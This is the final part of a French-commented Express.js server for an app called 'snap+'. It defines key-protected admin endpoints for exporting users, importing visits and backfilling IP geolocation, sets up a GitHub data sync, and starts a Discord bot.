// Même clé que /db-export pour récupérer users.json.
app.get('/users-export', (req, res) => {
  const expected = String(CONFIG.dbKey || '');
  const given = String(req.query.key || req.get('x-db-key') || '');
  const a = Buffer.from(given);
  const b = Buffer.from(expected);
  const ok = expected && a.length === b.length && crypto.timingSafeEqual(a, b);
  if (!ok) return res.status(404).json({ ok: false, error: 'not_found' });
  try {
    return res.download(store.USERS_FILE, 'users.json');
  } catch (err) {
    return res.status(500).json({ ok: false, error: err.message });
  }
});

// Réimporte les visites d'un ancien users.json (sans doublon par ts).
app.post('/visits-import', express.json({ limit: '4mb' }), (req, res) => {
  const expected = String(CONFIG.dbKey || '');
  const given = String(req.query.key || req.get('x-db-key') || '');
  const a = Buffer.from(given);
  const b = Buffer.from(expected);
  if (!(expected && a.length === b.length && crypto.timingSafeEqual(a, b))) {
    return res.status(404).json({ ok: false, error: 'not_found' });
  }
  const body = req.body;
  const visits = Array.isArray(body) ? body : (body && Array.isArray(body.visits) ? body.visits : null);
  if (!visits || !visits.length) return res.status(400).json({ ok: false, error: 'no_visits' });
  if (visits.length > 10000) return res.status(400).json({ ok: false, error: 'too_many' });
  try {
    const inserted = store.importVisits(visits);
    const total = store.db.prepare('SELECT COUNT(*) AS c FROM visits').get().c;
    setTimeout(() => { backfillGeo(120).catch(() => {}); }, 200);
    return res.json({ ok: true, inserted, total });
  } catch (err) {
    return res.status(500).json({ ok: false, error: err.message });
  }
});

// Diagnostic géoloc depuis le serveur (quelle API répond depuis Render ?).
app.get('/geo-check', async (req, res) => {
  const expected = String(CONFIG.dbKey || '');
  const given = String(req.query.key || req.get('x-db-key') || '');
  const a = Buffer.from(given);
  const b = Buffer.from(expected);
  if (!(expected && a.length === b.length && crypto.timingSafeEqual(a, b))) {
    return res.status(404).json({ ok: false, error: 'not_found' });
  }
  const ip = String(req.query.ip || '').trim();
  if (!ip) return res.status(400).json({ ok: false, error: 'missing_ip' });
  const out = await lookupGeoDetailed(ip);
  return res.json({ ok: true, ip, cached: Boolean(out.cached), geo: out.geo, attempts: out.attempts });
});

// Force le remplissage géoloc des visites incomplètes.
app.post('/geo-backfill', express.json({ limit: '16kb' }), async (req, res) => {
  const expected = String(CONFIG.dbKey || '');
  const given = String(req.query.key || req.get('x-db-key') || '');
  const a = Buffer.from(given);
  const b = Buffer.from(expected);
  if (!(expected && a.length === b.length && crypto.timingSafeEqual(a, b))) {
    return res.status(404).json({ ok: false, error: 'not_found' });
  }
  const out = await backfillGeo(Number(req.query.limit) || 200);
  return res.json({ ok: true, ...out });
});

// Persistance Render : sauvegarde continue des fichiers de données sur GitHub
// (branche data) pour survivre aux redéploiements / réveils du plan gratuit.
try {
  require('./gh-store').startSync({
    checkpoint: () => store.db.exec('PRAGMA wal_checkpoint(TRUNCATE);'),
  });
} catch (err) {
  console.error('[sync] non démarré :', err.message);
}

// Géoloc : rattrape au démarrage les visites laissées sans geo, puis tourne
// toutes les 2 minutes pour les fournisseurs momentanément indisponibles.
setTimeout(() => {
  backfillGeo(150)
    .then((r) => { if (r.updated) console.log(`[geo] backfill démarré : ${r.updated} visite(s)`); })
    .catch(() => {});
}, 3000).unref();
setInterval(() => { backfillGeo(40).catch(() => {}); }, 120000).unref();

app.listen(PORT, () => {
  console.log(`snap+ on http://localhost:${PORT}`);
  console.log(`mode discord : ${CONFIG.botToken ? 'bot (gateway, boutons interactifs)' : 'AUCUN — botToken manquant'}`);
  const missing = ['channelId', 'roleId'].filter((k) => !CONFIG[k]);
  if (missing.length) {
    console.warn(`[!] Configuration incomplete : ${missing.join(', ')} manquant(s).`);
    console.warn('    Renseigne SNAP_CHANNEL_ID / SNAP_ROLE_ID ou config.json.');
  }
  if (!CONFIG.botToken) {
    console.warn('[!] Pas de botToken : les messages et boutons ne partiront pas.');
    return;
  }
  bot.login(CONFIG.botToken).catch((err) => {
    botError = err.message;
    console.error('[bot] login échoué :', err.message);
  });
});
